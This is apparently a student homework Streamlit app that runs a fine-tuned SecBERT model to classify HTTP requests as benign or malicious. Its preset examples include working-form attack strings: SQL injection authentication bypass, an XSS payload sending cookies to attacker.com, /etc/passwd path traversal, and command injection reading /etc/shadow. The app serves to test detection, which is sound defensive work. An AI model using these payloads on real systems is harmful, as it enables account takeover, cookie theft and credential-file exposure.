```python
#!/usr/bin/env python3
"""
ISOM5160 Homework 3: Web-Attack Detection Streamlit Web Application
Student ID: 21405033
Patch: v1.2

Description:
    Loads a fine-tuned sequence classification model (SecBERT) from Hugging Face Hub 
    to evaluate incoming HTTP requests and identify malicious web-attack payloads.
    Includes interactive preset payload selection for seamless live demonstration.
"""

import os
import streamlit as st
from transformers import pipeline

# ==================== 1. Module-Level Constants ====================
MODEL_REPO = "lizzieamias/web-attack-detection-model"
PATCH_VERSION = "Patch v2 (Interactive Presets)"

# Predefined test payloads for quick demonstration and grading review
PRESET_EXAMPLES = {
    "-- Select an example payload or write custom --": "",
    "[Benign] Normal Home Page Request": "GET /index.html?user_lang=en-US HTTP/1.1",
    "[Benign] Product Catalog Query": "GET /products/view.php?category_id=45&sort_by=price_asc HTTP/1.1",
    "[Benign] JSON REST API Update": 'POST /api/v1/update_profile HTTP/1.1\n{"username": "student_user", "display_name": "Portal User"}',
    "[Attack] SQL Injection (Authentication Bypass)": "POST /login.php HTTP/1.1\nusername=admin' OR '1'='1' -- &password=anypassword",
    "[Attack] Cross-Site Scripting (XSS Cookie Theft)": "GET /search.jsp?q=<script>fetch('http://attacker.com/steal?cookie='+document.cookie)</script> HTTP/1.1",
    "[Attack] Path Traversal (Arbitrary File Read)": "GET /download.php?file=../../../../etc/passwd HTTP/1.1",
    "[Attack] Command Injection Payload": "GET /status.cgi?host=127.0.0.1;cat /etc/shadow HTTP/1.1"
}


# ==================== 2. Cached Pipeline Loader ====================
@st.cache_resource(show_spinner=False)
def load_prediction_pipeline():
    """
    Load the text classification pipeline from Hugging Face Hub.
    Cached across user sessions to minimize latency and CPU/Memory footprint.
    """
    hf_token = st.secrets.get("HF_TOKEN", None)

    try:
        classifier = pipeline(
            "text-classification",
            model=MODEL_REPO,
            device="cpu",  # Forced CPU execution constraint per assignment requirements
            token=hf_token,
            model_kwargs={"low_cpu_mem_usage": False},  # Mandatory flag per assignment instructions
        )
        return classifier
    except Exception as exc:
        st.error(f"Failed to load model from Hugging Face Hub: {exc}")
        st.info("💡 Tip: Verify your repository path or ensure HF_TOKEN is configured in Secrets if private.")
        return None


# ==================== 3. Main Application ====================
def main():
    # Print patch identification to server console on startup
    print(f"[*] Streamlit Application initialized. Running version: {PATCH_VERSION}")

    st.set_page_config(
        page_title="Web-Attack Detection System",
        page_icon="🛡️",
        layout="centered",
    )

    # Header and student attribution (Anonymous mode: Student ID only)
    st.title("🛡️ Web-Attack Detection System")
    st.caption(f"Student ID: **21405033** | Version: **{PATCH_VERSION}**")

    # Mandatory teaching prototype disclaimer
    st.info("⚠️ **Academic Notice:** This application is an academic teaching prototype, not an active production security control.")

    # Load model pipeline
    with st.spinner("Initializing AI Engine from Hugging Face Hub..."):
        classifier = load_prediction_pipeline()

    if classifier is None:
        st.stop()

    st.markdown("---")

    # User Input Interface
    st.subheader("Payload Inspection Panel")

    # Initialize session state for payload input text
    if "input_payload" not in st.session_state:
        st.session_state.input_payload = ""

    def on_preset_change():
        selected = st.session_state.preset_selection
        if selected in PRESET_EXAMPLES and PRESET_EXAMPLES[selected]:
            st.session_state.input_payload = PRESET_EXAMPLES[selected]

    # Quick test preset selector dropdown
    st.selectbox(
        label="🧪 Quick Test Presets (Optional - Pick an example to test):",
        options=list(PRESET_EXAMPLES.keys()),
        key="preset_selection",
        on_change=on_preset_change,
        help="Select a representative benign request or malicious exploit payload to automatically populate the input area."
    )

    user_input = st.text_area(
        label="HTTP request string, parameter payload, or log line to evaluate:",
        key="input_payload",
        placeholder="Example: GET /index.html?id=10 OR GET /login.php?user=admin' OR '1'='1 --",
        height=140,
    )

    col1, col2 = st.columns([1, 4])
    with col1:
        analyze_button = st.button("Analyze Payload", type="primary")
    with col2:
        if st.button("Clear Input"):
            st.session_state.input_payload = ""
            st.rerun()

    if analyze_button:
        # 🛡️ Robustness Check 1: Empty or whitespace-only input validation
        if not user_input.strip():
            st.warning("⚠️ Input is empty. Please provide a valid HTTP request or payload to scan.")
            return

        # 🛡️ Robustness Check 2: Length truncation (prevents memory spikes and server crash)
        truncated_input = user_input[:1000]
        if len(user_input) > 1000:
            st.warning("⚠️ Input exceeds 1000 characters. String has been truncated automatically for system stability.")

        try:
            with st.spinner("Analyzing semantic structure with SecBERT..."):
                results = classifier(truncated_input)

            if results and len(results) > 0:
                prediction = results[0]
                label = prediction["label"]
                score = prediction["score"]

                # Non-technical friendly label mapping
                is_attack = "1" in label or "LABEL_1" in label or "attack" in label.lower()

                st.markdown("---")
                st.subheader("Analysis Results")

                if is_attack:
                    st.error("🚨 **Threat Detected: Malicious Web Attack Payload**")
                    st.metric(label="Attack Risk Probability", value=f"{score:.2%}")
                    st.markdown("---")
                    st.markdown("**Actionable System Guidance (WAF):**")
                    st.markdown("- **Recommendation:** Block this request immediately at the reverse proxy / WAF tier.")
                    st.markdown("- **Action:** Quarantine the client session, flag source IP, and log payload metadata for SOC incident response.")
                else:
                    st.success("✅ **Benign Traffic: Safe Normal Request**")
                    st.metric(label="Safety Confidence", value=f"{score:.2%}")
                    st.markdown("---")
                    st.markdown("**Actionable System Guidance:**")
                    st.markdown("- **Recommendation:** Allow this request to proceed to the application backend.")
                    st.markdown("- **Action:** Forward telemetry to central monitoring for auditing and baseline profiling.")

        except Exception as exc:
            st.error(f"Prediction execution error: {exc}")


if __name__ == "__main__":
    main()
```
